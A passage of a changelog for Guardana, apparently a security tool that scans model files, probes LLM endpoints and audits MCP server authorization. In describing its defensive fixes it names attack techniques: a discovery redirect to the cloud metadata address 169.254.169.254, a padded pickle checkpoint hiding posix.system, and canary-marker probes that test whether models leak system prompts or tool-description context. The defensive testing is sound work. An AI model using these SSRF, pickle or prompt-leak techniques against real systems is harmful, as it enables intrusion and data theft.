  `monitor` blockquote spliced into the middle of a paragraph about `diff`.
- **`README.md` explained the Evaluator twice**, in two adjacent paragraphs saying
  the same thing, and its roadmap table jumped from 0.13 to 1.0 without the domain
  model that gates it.
- **`site/README.md` promised a `workers.dev` hostname its own config turns off**,
  named `v0.6.0` as the header marker, and said the page shows six checks out of
  thirty-two. The page says forty.

## [0.13.0] - 2026-08-09 — MCP in depth, and what a client may not conclude

### Added

**MCP, in depth: what a client can prove about a server it does not run.** Guardana
has spoken to a live MCP server since 0.5, and what it said was "list your tools".
Everything a deployed MCP server actually gets wrong sits a layer below that — a
token minted for a different service, a session id that is a counter, scopes that
cannot be reduced — and none of it is visible in a tool description. The controls
are settled rather than speculative (OAuth 2.1, PKCE, audience-bound tokens, no
token passthrough), so this is depth on a target Guardana already has. See
`docs/design/mcp-authorization-depth.md`.

- **Six new rules over a live server's authorization surface**, each testing an
  invariant the specification states as a `MUST`: a server that answers without a
  credential, an authorization surface no conforming client can use (no RFC 9728
  metadata, no authorization server named, a `resource` on another origin, no PKCE
  advertised), a bearer token the server could not have issued being accepted, a
  session id that is guessable or that authenticates a request on its own, scopes
  that cannot express least privilege, and a discovery address a client must not
  follow.
- **What each check refuses to conclude is part of the check.** A server that
  requires no credential cannot demonstrate audience validation, so the audience
  probe reports `inconclusive` there rather than putting a critical finding on every
  development server. A server that rejected the forged token has rejected *that
  token*, and the rule is titled for that narrow claim rather than for the one it
  cannot support. An stdio server does not declare the capability at all — the
  specification says stdio takes credentials from the environment instead of
  following the authorization spec — so those rules are **skipped with a reason**,
  which `fail_on_skipped` can make fatal, rather than reporting nothing about a
  server they never examined.
- **`guardana plan probe --mcp` prices an MCP run without contacting the server.**
  Reading a manifest cost two requests; the authorization checks send around a
  dozen, which is the number somebody wants *before* pointing this at production.
  The ceiling it reports is deliberately higher than any run spends — each rule
  declares what it would cost alone, because a plan cannot know which one runs
  first and buys the observation the rest then share. An **stdio server is priced
  by refusing**: working out what it would cost means starting it, and starting the
  thing under examination is the one thing this command must not do.
- **`--url` and `--model` are no longer required when `--mcp` is.** The documented
  incantation had become `--url unused --model unused`, and a placeholder a user is
  told to type is a field nobody reads. Naming neither is refused by name.
- **The threat model records what changed underneath it.** `T2` covered a target
  that *answers*; since MCP discovery a target also **chooses an address Guardana
  fetches**, which is a different actor. It now separates the two — an address the
  target picks is refused and reported, an address the operator types is followed
  deliberately, because scanning an internal endpoint is this tool's normal case —
  and replaces a residual-risk note that had promised a metadata-endpoint denylist
  as "v0.7 work" for five releases.
- **A server nobody could reach is not a secure server, and all six say so.** Every
  one of them declines with the invariant it would have established named, because
  silence from a rule means the invariant *holds* — and a report where three checks
  said "not established" while three said nothing at all invites reading the second
  three as clean.
- **`--mcp-token-env`**, so Guardana can probe an MCP server that requires
  authentication at all — which it previously could not. Read from the environment
  rather than an argument, and the value never reaches a report at any privacy
  level. The two checks that need it say so and name it when it is absent.
- **Guardana never calls a tool on an MCP server.** Every observation is made with
  `initialize`, `tools/list` and unauthenticated `GET`s of the discovery documents.
- **The SSRF guard and the check are the same code path.** Discovery is the one
  place in MCP where the server picks a URL and the client fetches it. Guardana
  refuses an address that resolves to the cloud metadata endpoint, into the network
  running the scan, or uses a scheme a client must reject — and the refusal *is* the
  finding, because a scanner that followed the URL to prove it was dangerous would
  have performed the attack in order to report it.
- **The OWASP MCP Top 10 is installed as a seventh catalogue** (`MCP01:2025` …
  `MCP10:2025`), pinned to `version 0.1` because it is a beta document whose next
  revision is expected in October 2026 — one of its entries is already rendered two
  ways in two places OWASP publishes. `guardana taxonomy` shows it.
- **The approved MCP manifest now covers the whole tool declaration.** A server
  could widen an input schema, add a parameter or rewrite a property description
  while every word of the prose stayed the same, and the pin stayed green. Pin
  schema **1 → 2**; a version 1 pin still loads and still compares descriptions, and
  every run that uses one carries a note saying which drift it cannot see, because
  reading it silently would claim coverage the document cannot support.

### Fixed

- **The MCP meter counted half of what a run spent.** One session is two JSON-RPC
  calls, `initialize` and `tools/list`, and the meter recorded one — while the rule
  declared "one request", so the test comparing the two agreed with both and stayed
  green. Metering moved into the transport seam: every call reserves before it is
  sent and records after it returns.
- **`--max-requests` now bounds an MCP probe instead of refusing to run it.**
  `McpServerTarget` never implemented `apply_budgets`, so it inherited the base
  class's refusal of any ceiling — fail-closed and fine while a run cost two calls
  nobody would budget, and useless now that an authorization probe costs a dozen.
- **A run that stopped early no longer prints the tick people scroll for.** The exit
  code said `6` and the saved run said `stopped_by: budget_exhausted` with an
  `indeterminate` gate, while the terminal said `✓ No findings.` over a run that
  ended after two rules. `StopReason` exists because "a report that does not say it
  was cut short reads as a complete pass"; the human renderer was the one output
  that did not say it. Found by running `probe --mcp --max-requests 3` against a
  live server and reading the output rather than the exit code.
- **An stdio MCP server left its pipes open.** `close()` terminated the process and
  released neither descriptor, so a long `monitor` run accumulated a pair per cycle.

And **eight defects an adversarial review found in this release's own code**, before
any of it shipped. Six were the same shape — a confident answer the code had not
earned:

- **A tool listing delivered over SSE read as a refusal.** A streamable-HTTP MCP
  server routinely answers a POST with `text/event-stream`, and this client asks for
  it by name in every `Accept` header — but the authorization observations parsed
  the body with a plain `json.loads` while the JSON-RPC reader unwrapped the frame.
  One wire format, two readers, and the one that drifted silenced the
  unauthenticated-access, audience and session checks at once *and* made the
  discovery check report a HIGH about missing metadata on an open server. There is
  one reader now.
- **A reply nobody could parse counted as a refusal.** `False` meant "the server
  declined"; an unreadable `200` was folded into it, which is a pass on a question
  that was never answered. It is a third answer now, and it reads `inconclusive`.
- **A redirect walked straight past the discovery guard.** The guard checked the
  advertised address once and `urlopen` then followed up to ten hops unchecked, so a
  server that answered its own well-known path with `302 Location:
  http://169.254.169.254/…` was followed there. Every hop is checked now, the
  refusal is reported by `guardana.mcp.discovery_target`, and the response is closed
  rather than leaked on the way out.
- **The session verdict depended on which rules were selected.** The sample reused
  ids recorded by other sections, so on a server issuing one session per credential
  `session_binding` alone reported a critical finding while the same server with
  `token_audience` also selected reported nothing. A profile exclusion must not
  change what is true about the target; the sample is its own handshakes now.
- **An injected transport left the authorization probe on the real network.**
  Replacing the JSON-RPC half does not replace the HTTP half, and the target claimed
  the capability anyway — so tests that believed they had no network made outbound
  requests, saved only by an NXDOMAIN.
- **A conforming deployment was reported for naming a different origin** when the
  operator wrote `:443` out: RFC 9728 documents omit the default port, and the
  comparison was made on the netloc verbatim.
- **`--mcp-token-env` naming an unset or empty variable was not refused.** The run
  then told the operator to pass the flag they had passed — or, for an empty
  variable, treated a credential as present while sending no `Authorization` header
  and blamed the server for issuing no session id.
- **A test that could not fail.** `test_the_maintainer_readme_is_not_published`
  matched the whole of `site/.assetsignore`, whose comment quotes the URL of the
  incident — so deleting the actual ignore entry kept it green.

**The mapping is true again.** OWASP published the 2026 edition of the LLM Top 10
on 3 August 2026 and re-ranked seven entries without renumbering into empty space:
`LLM07` used to be System Prompt Leakage and is now Misinformation, `LLM05` used to
be Improper Output Handling and is now Data and Model Poisoning. Nothing Guardana
published was a lie — the `framework` field on every reference has always said
`OWASP-LLM-2025` — but the short id a report renders meant one thing to this build
and another to an auditor who looked it up, and every saved run widened the gap. See
`docs/design/taxonomy-editions.md`.

- **A framework reference is now scheme + edition + local id.** `OWASP-LLM/2025/LLM07`
  and `OWASP-LLM/2026/LLM07` are different controls that share a string, and both are
  installed. Titles and ranks became display data. Every `framework` string Guardana
  has ever written is reproduced byte for byte, so no stored document changes meaning.
- **Framework catalogues are immutable data files with a digest** — six of them, under
  `guardana/core/taxonomy/catalog/` — and every run pins those digests. A report is
  readable in three years without asking which edition was installed.
- **A rule carries both editions where the semantics genuinely overlap.** The canary
  system-prompt check is `LLM07:2025` *and* `LLM08:2026`. What never happens is a
  silent remap onto the matching number, which would file it under Misinformation.
- **The crosswalk is data with explicit relations** — `exact`, `broader`, `narrower`,
  `related` — because the 2026 edition redrew its categories as well as re-ranking
  them, so most pairs are not equivalences. It is read, never applied: a stored
  reference is upgraded only in memory, when somebody asks.
- **`guardana taxonomy`** lists the installed catalogues with their digests, or
  explains one reference and what it corresponds to in another edition. Without it,
  learning that a rule must say `LLM01:2025` meant reading the engine's source.
  See [`docs/usage-taxonomy.md`](docs/usage-taxonomy.md).
- **A coverage fingerprint on every run** (`run.coverage`): one digest over the rules
  and their declared trial counts, the evaluators, the target's capabilities, the
  catalogue digests and any protocol version the target negotiated. This is the
  missing half of the promise `rules_run` started — a run with fewer applicable
  checks must never read as an improvement, and `diff` now says *the reach changed*
  instead of folding it into what was found. A run that recorded no fingerprint is
  reported as **unknown reach**, never as equal reach.
- **`guardana.agent.hidden_context.tool_schema`** — the check the 2026 edition's
  `LLM08 Hidden Context Exposure` asks for directly. A marker planted fresh per run
  inside a *tool description* — hidden context the model reads as trusted
  instruction, carrying internal service names in a real deployment. A robust model
  paraphrases what a tool does; reciting the marker is proof.
- **`guardana.prompt.cost_asymmetry`** and the **`amplification`** evaluator —
  `LLM06:2026`, up four places and reframed as cost asymmetry. Not how long a reply
  is but what it cost relative to the request: a twelve-character prompt answered
  with hundreds of times its own length is an operator paying for an attacker's
  request. Measured on characters, so it works against a provider that reports no
  token counts at all.

### Fixed

Five defects an adversarial review of released 0.12 code found under a green gate.
Two of them were found by *running* the tool rather than by reading it, which is
now the third sieve this project uses on purpose.

- **A pickle padded past the per-member read cap was scanned clean, and reported
  nothing at all.** `pickle_opcode` reads at most 64 MB of each ZIP member — a
  bound that exists so a crafted checkpoint cannot exhaust memory — and threw away
  the fact that it had hit it. Deflate makes that cheap to exploit: **a 66 KB
  `model.pt` hid `posix.system` behind 65 MB of padding and produced zero
  findings**, no CRITICAL and not even the LOW "unscanned" the rule emits
  everywhere else it cannot see. The rule's own docstring already promised
  otherwise: "anything it cannot fully parse becomes a visible finding, never a
  silent clean."
- **The same silence covered an unresolvable `STACK_GLOBAL` inside a ZIP member.**
  A crafted stream whose operands this scanner cannot model — but an unpickler may
  well resolve — reports LOW "unscanned" as a raw `.pkl`, and reported nothing at
  all as a member. `torch.save` writes a ZIP, so the quiet half was the half a real
  checkpoint takes. Both are now decided by one question — was this still parsing as
  a pickle where the rule stopped? — and only then reported, so a real checkpoint's
  tensor storages (larger than the cap, and not pickles) and its one-byte
  `archive/version` stay quiet. That last one is not hypothetical: the first version
  of this fix put a finding on every honest checkpoint, and the existing
  benign-archive test is what caught it.
- **`probe` enforced its request budget once per pass instead of once per run.**
  A canary rule runs in a pass of its own, against a target whose system prompt
  carries that rule's marker, and the target owns the meter that holds the ceiling
  — so each pass started from zero. `--max-requests 5` sent **10** requests against
  the shipped catalog, and the overshoot grew with every canary rule installed,
  while `guardana plan` went on quoting the ceiling as the whole run. Every pass now
  shares one meter, and the manifest reports that meter rather than the sum of the
  passes' overlapping snapshots.
- **`guardana-collector finding list` counted sightings and printed them as runs.**
  A rule that names three bad packages in one `requirements.txt` shares one identity
  across all three, so a *single* scan listed "3 runs" — and the question the column
  exists to answer, printed in its own help text and in
  [`docs/usage-collector.md`](docs/usage-collector.md), is "has this been there
  since Tuesday, or is it new". It now counts distinct runs.
- **An empty model reply was graded as a clean pass.** `content: null` was already
  refused at the transport, because `str(None)` would be graded as the word "None";
  `content: ""` is the same absence in a shape that types fine — an Azure content
  filter returns it, and so does an assistant turn that carried only tool calls.
  It reached the evaluators as a string, where `canary` found no marker in it and
  answered **pass at 0.95 confidence** on a reply carrying no evidence in either
  direction. `Exchange.reply_text` is the seam where that decision belongs, and it
  now reports a blank final turn as no reply, so every evaluator inherits one answer.

Two more, uncovered while building the tool-schema check above — both the same
shape as the five, and both found by asking what would happen if the marker were
never planted rather than by reading code that looked right:

- **A canary planted in a tool *schema* was never actually planted.**
  `TrajectoryRule.with_canary` substituted the fresh per-run marker into tool
  results only, so a rule carrying its marker in a tool description would have hunted
  for a token nobody handed the model — the evaluator finds nothing, and the rule
  reports a confident pass for a model that disclosed everything. Found while writing
  the rule that needs it, which is why that rule ships with a fixture asserting the
  fresh marker reaches the description.
- **A declared canary that nothing plants is now a load-time error.** The gate
  covered rules graded by the `canary` evaluator and demanded
  `requires: [plant_system_prompt]`; it said nothing about `tool_call`, which grades
  a marker leaving through a tool argument, and nothing about an agent rule that
  carries its own marker. It is now keyed on the declared `expect.canary` and
  satisfied by any of the three routes a marker can actually reach a model by.
- **The example third-party rule pack named a bare `LLM06`.** Its YAML is the
  one file in this repository that stands in for everybody else's rule pack, and
  every local gate passed over it: `examples/custom_rule` is isolated from the main
  test environment on purpose, so `uv run pytest` never loads it. CI caught it. The
  command is now in the gate list in `CLAUDE.md`, where the six that miss it are.

### Changed

- **Saved runs move to schema 3, the collector envelope to 8.** Both carry the
  *title* of each framework reference beside its framework and id: a short id is not
  self-explanatory once a framework has two editions, and the collector holds no
  catalogue to look one up in — by design, since it never depends on the engine.
  Older documents migrate forward in memory one step at a time, and the title is
  recovered from the installed catalogue for the exact `(framework, id)` pair the
  document already carries. Nothing is guessed and no reference is remapped.
- **`Rule.digest()` no longer covers the framework mapping.** A rule remapped to a
  renamed standard sends the same prompts and grades them the same way, so it is not
  a different test. Leaving the mapping in would have made `diff` announce that every
  rule "changed definition" in this release — true of the declaration, useless to a
  reader, and it would bury the one rule whose corpus really moved. Across a version
  boundary `diff` now says a digest moved without asserting why, because there a
  digest moves when a rule changes *and* when what a digest covers changes.
- **A framework reference in a rule names its edition.** `taxonomy: [LLM01]` is now a
  load-time error listing the editions that define it. This is **breaking for a
  third-party YAML rule pack** that names OWASP ids, and it is deliberately breaking
  rather than defaulted: any default would silently change what a rule claims to an
  auditor the day a catalogue is added. A framework that publishes no editions keeps
  its bare ids — `AML.T0051` and `supply-chain` are unchanged. The Python constants
  gained the same suffix (`OWASP_LLM03_2025`, `OWASP_ASI01_2026`).
- `TrackedFinding.occurrences` is now `TrackedFinding.runs`, because that is what
  it counts and what every caller already claimed it counted.

### Documentation

- **`docs/` pages state counts as fact, and now a test pins them to the registry**
  like `FEATURES.md` and `site/index.html` already were. Both had drifted:
  `how-it-works.md` described eight runtime rules through the five agentic checks
  that took the number to thirteen, and `usage-scan.md` showed a dogfood transcript
  claiming seventeen rules ran when nineteen do.
- **Every design document opens with a status, and a test says so.**
  `collector-domain-model.md` still read `proposed · Target: v0.7 · Current
  maturity: experimental` four releases after persistence, authentication and
  tenancy shipped; it is now `superseded by` the five documents that replaced it,
  with the body kept as the record. `enterprise-readiness-plan.md` had no status
  line at all and now carries one. The existing staleness test deliberately exempts
  `docs/design/` — a design document is allowed to state the problem it solved —
  which is exactly why the status line needed its own check.
- `ROADMAP.md` said five evaluators ship; the generated catalog lists six.
- **The plugin-trust snippet in `SECURITY.md` named an API that does not exist**, so
  the one page telling somebody how to bound an untrusted rule pack could not be
  followed.
- **The landing page's deployment is written down rather than clicked.** `wrangler.jsonc`
  at the repository root pins one public hostname (`workers_dev` and `preview_urls`
  off), and `site/.assetsignore` keeps the maintainer README out of the published
  site — it had been served at `/README.md`.

## [0.12.0] - 2026-08-07 — verification where the developers already are

### Added

- **`guardana.testing.assert_secure` — Guardana as an ordinary `pytest`
  assertion.** A security check that needs its own command, its own pipeline stage
  and its own report is a check somebody runs on Tuesdays; a team already runs
  `pytest`. `assert_secure(target, preset="ci")` takes a path or any `Target`,
  runs the same rules through the same `Runner`, applies the same redactor and
  asks the same three-state gate as `scan` and `probe`, and raises
  `SecurityAssertionError` (an `AssertionError`) with a readable report. On a pass
  it returns the `ScanResult`, so a test can go on to assert something narrower.
  Deliberately **not** a second engine: a check that passes here and fails in CI is
  a fact about the target, never a disagreement between two implementations of
  "secure". [`docs/usage-testing.md`](docs/usage-testing.md).
  - **A run that could not reach a verdict raises too**, and says which it was.
    An empty registry, an over-narrow profile, an endpoint that was down, a check
    that could not grade — every one of those is indistinguishable from a clean
    result until somebody makes it not be, and a test suite is where that goes
    quiet. `.outcome` carries `FAIL` or `INDETERMINATE`; `.result` carries the
    channels.
  - **The failure message is redacted** by the profile's privacy policy before it
    is raised. The message goes into a CI log, which is a file on somebody's build
    server, and a security tool that writes the credential it just found into one
    has made a second incident out of the first.
  - **A path that does not exist refuses**, rather than scanning nothing and
    passing — the same refusal `guardana scan` makes, for the same reason.
- **`guardana.adapters.langchain` — verify the model your application actually
  calls.** `langchain_target(chat_model)` wraps any LangChain chat model as a
  Guardana target, so a probe goes through the client, credentials and
  configuration that object carries instead of an endpoint underneath it that
  nobody deployed. `langchain` is **never imported**: the adapter is duck-typed
  against `invoke`, so `guardana-core` gains no dependency and no release of the
  framework can break the tool that checks it. An object that is not a chat model
  is refused when the target is built, not on the first prompt of a paid probe; a
  reply with no text is an error rather than an empty string, because an empty
  reply grades exactly like a well-behaved model. Reported token usage is counted,
  and an absent count is recorded as unknown rather than zero. Tool calling is
  deliberately not wired up — the agentic rules skip and say so.

### Fixed

- **Evidence redaction covered two channels out of three: `errors` went out
  untouched.** A `CheckError.reason` is an exception message, and an exception
  message is written by whoever raised it — a third-party rule, a provider, a
  parser handed the model's own reply. `post_json` puts 120 bytes of an
  unparseable response into one, and a gateway refusing a request routinely quotes
  the credential it refused. That text reached the JSON report, the SARIF file and
  the collector envelope through the one seam that exists to stop it, on the very
  path whose comment says it "must not depend on whoever wired the reporter up".
  Its *length* had been bounded from the start, which is the half that does not
  keep a secret out of a report. `redact_result` now redacts all four channels, and
  the renderer-seam test carries an error whose reason contains a fake credential,
  so every renderer is held to it.
- **`--preset ci` silently turned redaction off.** A preset "tunes only the
  failure bar" by its own docstring, and inherited `Profile`'s library default of
  `full` evidence — so the most CI-shaped way to run this tool was also the only
  one that stopped redacting what the target said. Secrets were still removed at
  every mode; email addresses were not. Every preset now carries the same privacy
  policy `default_profile()` does.
- **`key revoke` was recorded in the audit log under no tenant.** `key.create` was
  filed against a project and `key.revoke` against nothing, so `audit list
  --project acme/web` showed every credential a team was given and none that were
  taken away — the half somebody investigating actually came for. `revoke_key` now
  writes its own audit row, in the same transaction and under the project the key
  reached, exactly as `store_key` does.
- **A tracked finding's dates came from a second clock.** `received_at` came from
  the store's injectable clock and the sighting from a wall-clock read, so a
  finding's `first_seen` could disagree with the run that first saw it — and
  migration `0006` built those dates from `received_at`, which would make
  backfilled rows and new rows mean different things.
- **Dead code in the collector, with a docstring contradicting what ships.**
  `_refuse_a_dashboard_that_cannot_load` explained at length why the panel is
  refused on an authenticated collector, which 0.11 deliberately stopped doing when
  the panel gained sessions. Removed.
- **A comment in `delete_organization` described a cascade that does not happen.**
  The `org.delete` event is filed under no tenant on purpose, so it outlives the
  organization it describes; the comment claimed the opposite, and a comment that
  misdescribes its own code is the same defect as documentation that does.

### Documentation

- **The maintainer runbook now says to make the container packages public.** A
  package created by a workflow is private whatever the repository's visibility
  is, so the first release pushed two images that the very command the
  documentation tells users to run could not pull. Found by pulling one with no
  credentials, which is the only way to find it: logged in, it works.

## [0.11.0] - 2026-08-06 — life after a finding arrives

### Added

- **A finding is an entity, with a lifecycle and waivers that expire.** The
  collector recorded every sighting and nothing anybody decided, so triage lived
  in a spreadsheet while the one place with the history knew nothing about it.
  `finding status` records `acknowledged` / `in_progress` / `resolved` /
  `false_positive` with an owner; `finding waive` accepts a risk with an
  approver, a reason and a date it lapses — all three required, because a waiver
  that never comes back is a permanently disabled check with better manners.
  Migration `0006` builds the entity from what is already stored, so a collector
  that has been running for months arrives with its history rather than an empty
  list.
  - **A `resolved` finding reopens when it is seen again.** The transition the
    model exists for: a fix that did not hold must not stay green because
    somebody once ticked a box. `false_positive` stays — the identity *is* the
    rule plus the location — and `accepted_risk` is undone by its date, not by a
    sighting.
  - **Expiry is applied when you read.** The collector runs no scheduler, so a
    status that only became correct when a job ran would be quietly wrong in
    between; a lapsed waiver lists as `open` and says which waiver ran out.
  - **It is not a second definition of accepted risk.** A collector waiver never
    changes a build's exit code — that is `guardana baseline`, next to the code —
    and both docs say so, with the same three fields and the same expiry rule.
  - Identities are addressed by unique prefix, like git; an ambiguous one is
    refused with the candidates and nothing is changed.

- **An audit log, and the column it fills.** Every state change — keys created and
  revoked, tenants created, renamed and deleted, findings triaged, schema migrated
  and rolled back — is recorded with its actor, and **every row says what kind of
  actor it was**: a `key` was presented and matched, a `cli` name was asserted by
  somebody who can already reach the database. Calling the second one
  authentication would be the same false green this project refuses in a verdict.
  `api_keys.created_by`, which has existed since 0.8 with nothing filling it, is
  now filled by the same actor, and a stored submission records **which key wrote
  it** — the open question the tenancy design left. Reads are not logged: a log
  that grows with every dashboard refresh is a log nobody reads.
- **Retention, and deleting things on purpose.** `retention set|show|apply` per
  project, with `--dry-run` first and a **refusal when no policy is set** —
  deleting on a default is a collector that removes evidence because nobody said
  not to. Applying is a command, never a background job, so "what deleted my
  evidence" is answerable from the audit log rather than from source. Retention
  never prunes the audit log, and a tracked finding **outlives its occurrences**,
  so a finding that reappears after a prune is not re-triaged from scratch.
  `project delete` and `org delete` both demand `--yes`, and deleting an
  organization refuses while it still holds projects. `system merge` moves a
  typo's runs onto the real system — the one operation here that edits the past,
  and the reason an inventory stays trustworthy.

- **The panel works on a collector that requires keys.** It used to refuse to
  mount there, correctly — a browser has nowhere to put a bearer token, so every
  panel would have loaded empty. Now the browser **signs in with a read-scoped
  key**, kept in an `HttpOnly`, `SameSite=Strict` cookie the page cannot read;
  `key revoke` ends the session and there are no user accounts to invent. The rule
  the design rests on is enforced in the guard, not left to a browser flag: **the
  cookie authenticates reads and nothing else**, so a page on another origin
  cannot make a signed-in operator's browser submit findings.
- **Limits on ingest.** A request-body ceiling (`GUARDANA_MAX_BODY_BYTES`, 8 MiB,
  `413`) counted in **bytes off the wire** rather than from `Content-Length` — a
  header is a claim, and a chunked request need not make one — and a per-caller
  rate limit (`GUARDANA_RATE_LIMIT_PER_MINUTE`, 120, `429` with `Retry-After`).
  A value that is not a number is refused at start-up instead of quietly becoming
  "no limit"; `0` turns a limit off and is something somebody typed. Liveness and
  readiness are never limited, because a readiness probe answered `429` is a
  rolling deploy that stalls. The limiter is per worker process and says so.

### Fixed

- **`finding list --status` returned a short page.** The filter ran after the
  limit, so asking for five open findings could return three while more existed —
  a listing that understates how much there is, which for findings is the wrong
  direction to be wrong in. It now filters in SQL, expiry included, so a lapsed
  waiver is found by asking for `open` and never by asking for `accepted_risk`.
- **The body-size check buffered the whole request before refusing it.** It now
  turns away a declared oversize before reading a byte, and cuts off a chunked
  request as it arrives rather than measuring it afterwards.
- **The rate limiter kept one entry per caller forever.** An unauthenticated
  collector keys on the peer address, so a long-running process facing the
  internet grew a dictionary that nothing emptied.
- **A usage error from the collector CLI reported itself as a database outage.**
  An ambiguous identity prefix came back as "could not reach the database", which
  sends an operator to look at PostgreSQL while PostgreSQL is fine — the same
  mistake as reading a database outage as a rejected credential. Found by running
  the command, and now exits `3` with the candidates listed.

## [0.10.0] - 2026-08-06 — company-ready

### Fixed

- **A mistyped `--reporter` URL ended a run with a traceback and an exit code
  outside the documented table.** It is a usage error, so it now exits `3` — and
  it is checked *before* the run starts rather than at submission time, because
  the submission is the last thing a run does: a probe that spends its whole
  budget and only then finds out the URL was a typo has verified something and
  told nobody.
- **The message told people their hostname was an unsupported scheme.**
  `server://collector.example.com:8000` reaches `urlsplit` as a bare `host:port`,
  which parses as a *scheme* of `collector.example.com` — so the tool reported
  exactly that, and sent the reader after entirely the wrong thing. It now names
  the URL it was given and both forms that work. The scheme stays required: a
  guessed `http://` would ship evidence in plaintext to a remote host, and a
  guessed `https://` would break every local evaluation.

### Added

- **The development Compose file now creates the database it documents.** Its own
  instructions told you to point a collector at `guardana`, and it only ever
  created `guardana_test` — so following them produced `database "guardana" does
  not exist`. Found by running the documented command, not by reading it. On a
  volume that already exists, recreate it or create the database by hand; the
  init script says how.
- **A clean install is now a gate, not a ritual.**
  `scripts/clean_install_check.py` builds an empty virtualenv, installs the five
  distributions into it and runs the commands the documentation tells people to
  type — asserting the **exit code** of each, not just that nothing crashed. A
  scanner whose rule catalog failed to load prints "no findings" and exits `0`,
  so the check scans a deliberately malicious fixture and requires a `1` as well
  as scanning clean input and requiring a `0`. It runs in CI on every push, in
  `release.py`'s gate, and inside the release workflow *before* the upload step.
  This is the defect class that got `0.9.0` tagged and cancelled; it was found by
  hand, and finding it by hand is not a control.
- **Backup and restore, exercised rather than described.** The documented
  `pg_dump`/`pg_restore` procedure is run by the test suite: it restores into a
  database that never held the data — restoring over the live one passes even
  when the dump is half-written — reads the result back through the same
  tenant-scoped store the server uses, checks the restored database reports the
  same applied migrations, and then writes to it, because a restore you cannot
  write to afterwards is half a restore. Running it for the first time found a
  real trap, now documented and refused by the test: **`pg_dump` 17 produces a
  dump that cannot be restored into PostgreSQL 16**, so a backup can look fine
  every day and fail on the one day it matters. Take the dump inside the database
  container, where client and server cannot drift apart.
- **A production deployment guide, and the Compose file it describes.**
  [`docs/deployment.md`](docs/deployment.md) covers standing a collector up,
  putting TLS in front of it, upgrading it in the right order, what to watch, and
  what this deployment still does not give you. Every credential in
  `deploy/docker-compose.yml` is `${VAR:?}` — Compose refuses to start rather
  than fall back to something guessable — the database publishes no port, the
  collector publishes on loopback so terminating TLS is a deliberate act, and
  migrating is a one-shot command rather than something a restart does to you.
  Written by running it: `migrate`, `up`, `bootstrap`, a scan reporting into it,
  and `run list` reading the run back.
- **CI beyond GitHub.** Copyable templates for **GitLab** (includable from a
  remote URL), **Jenkins** and **Azure DevOps**, plus a one-line generic
  container pipeline for anything else — all running the published image, so the
  version of Guardana in a pipeline is a tag somebody pinned. Three properties
  are held by tests rather than by review, because they are the three a copied
  pipeline gets wrong: the exit code reaches the platform (no `allow_failure`, no
  `continueOnError`, no `|| true`), the report is published on the run that
  *failed* rather than only on the green ones, and the entrypoint is overridden
  where the platform wraps commands in its own shell. The generic recipe
  redirects on the host rather than writing inside the container, so the
  workspace can be mounted read-only and no file arrives owned by a uid the CI
  does not have.
- **An SBOM and provenance on every release.** One CycloneDX document per
  distribution — `guardana-cli`'s bill of materials is not `guardana-server`'s,
  and a merged one would tell a collector operator they had installed Typer —
  attached to the GitHub Release, plus Sigstore build provenance over the built
  distributions and PyPI's own PEP 740 attestation, plus an SBOM and provenance
  beside each container image. Generated by `uv export` from the same `uv.lock`
  the tests resolve against, so there is no second resolver to disagree with the
  first, and each written file is read back and checked against that package's
  own metadata before the release keeps it. CI does the same on every push, so a
  tag is never the first time a release artifact is produced. `SECURITY.md` has
  the commands to verify it all.
- **Official container images for both halves.**
  `ghcr.io/guardana/guardana` (the CLI) and `ghcr.io/guardana/guardana-collector`,
  published on every release for `linux/amd64` and `linux/arm64`, with an SBOM and
  a signed provenance attestation pushed alongside each. Two-stage builds, so no
  build tooling ships; a fixed non-root uid, so a deployment can pin `runAsUser`
  and a mounted volume's permissions are predictable. Tags are the exact version,
  the moving minor, and `latest` — and a prerelease moves neither of the last two.
  Both are **built and run** in CI on every push (`scripts/image_smoke.py`), not
  first at the tag: among the checks is a scan of the deliberately malicious
  fixture that has to exit `1` from inside the image, because an image whose rule
  catalog failed to ship reports "no findings" and exits `0` forever. CI caught
  what a Mac could not: a workspace only its owner can read is unreadable to the
  image's non-root user, so a scan of it **refuses** rather than reporting an
  empty directory — `--user "$(id -u):$(id -g)"` is the documented answer, and
  the smoke test now proves that answer works.
- **`guardana-collector serve`** — the collector starts with a command instead of
  an ASGI factory string. It binds **loopback** unless `--host 0.0.0.0` is typed,
  builds the app before the server starts (so a storage backend nobody chose and a
  collector that could authenticate nobody are refused in words, with an exit code
  from the table, rather than as a traceback out of a worker), and is the one
  command dispatched without opening a database connection of its own — a
  collector must be able to start while its database is still coming up and then
  say so on `/readyz`. The ASGI server is a new **extra**,
  `pip install "guardana-server[serve]"`, deliberately not a dependency.
- **The declared-dependency check now covers all five packages, and the
  namespace.** It was written for `guardana-cli` and only ever asked about that
  one. It now asks about every distribution, and asks a second question the
  first cannot: `packages_distributions()` maps top-level module names, so all
  five packages answer to `guardana` and a package importing a sibling it never
  declared is invisible to it.

## [0.9.1] - 2026-08-05

### Fixed — a clean install did not start

- **`guardana` crashed on every command in a fresh environment**, with
  `ModuleNotFoundError: No module named 'click'`. `guardana.cli.main` imported
  `click` to make usage errors exit `3`; Typer used to bring it, and **Typer 0.26
  vendored Click and dropped the dependency**. Nothing in the gate could see it —
  the gate runs where click is installed for other reasons — and it was found by
  installing the released packages into an empty virtualenv and running them.
  Whichever Click a given Typer raises from is now patched, neither is required,
  and finding *none* of them raises rather than silently letting a usage error
  exit `2` against a documented table a pipeline gates on.
- **`guardana-cli` imported `yaml` without declaring `pyyaml`.** It worked because
  `guardana-core` brings it, and a dependency that is only there transitively is
  one a dependant can drop without anybody noticing until a clean install fails.
  Found by the test written for the defect above, on its first run.
- Two tests now hold that line: one resolves every declared distribution to the
  modules it actually provides (`pyyaml` provides `yaml`, and guessing from the
  name would have passed while the hole stayed open) and fails on any third-party
  import nothing declares; the other simulates the clean-install condition and
  asserts a usage error still exits `3`.

## [0.9.0] - 2026-08-05

### Added

- **The collector knows whether a run passed.** A submission said which rules ran
  and what they found, and nothing about the run itself — so "is production
  failing" had no answer in it, because findings without a verdict cannot
  distinguish a failing run from one whose findings a baseline waived. Envelope v7
  carries the run's **gate**, its id, when it actually ran, which build produced
  it, what redaction was applied and what it cost. **An absent gate is recorded as
  unknown and never as a pass**: a fleet with one old agent must not read as green
  because the old agent could not speak.
- **A finding is followed across runs.** Each finding carries the identity
  `guardana.core.diff.finding_identity` has computed since 0.6 — the rule and where
  it was found, never the evaluator's rationale. Computed by the engine and only
  there: the collector does not depend on `guardana-core`, so recomputing it would
  put a second definition of "the same finding" in a package that cannot import the
  first. `guardana-collector finding list` groups by it and says how many runs saw
  each and when, which is the "has this been there since Tuesday" question.
- **A retried pipeline job is stored once.** The same run id in the same project is
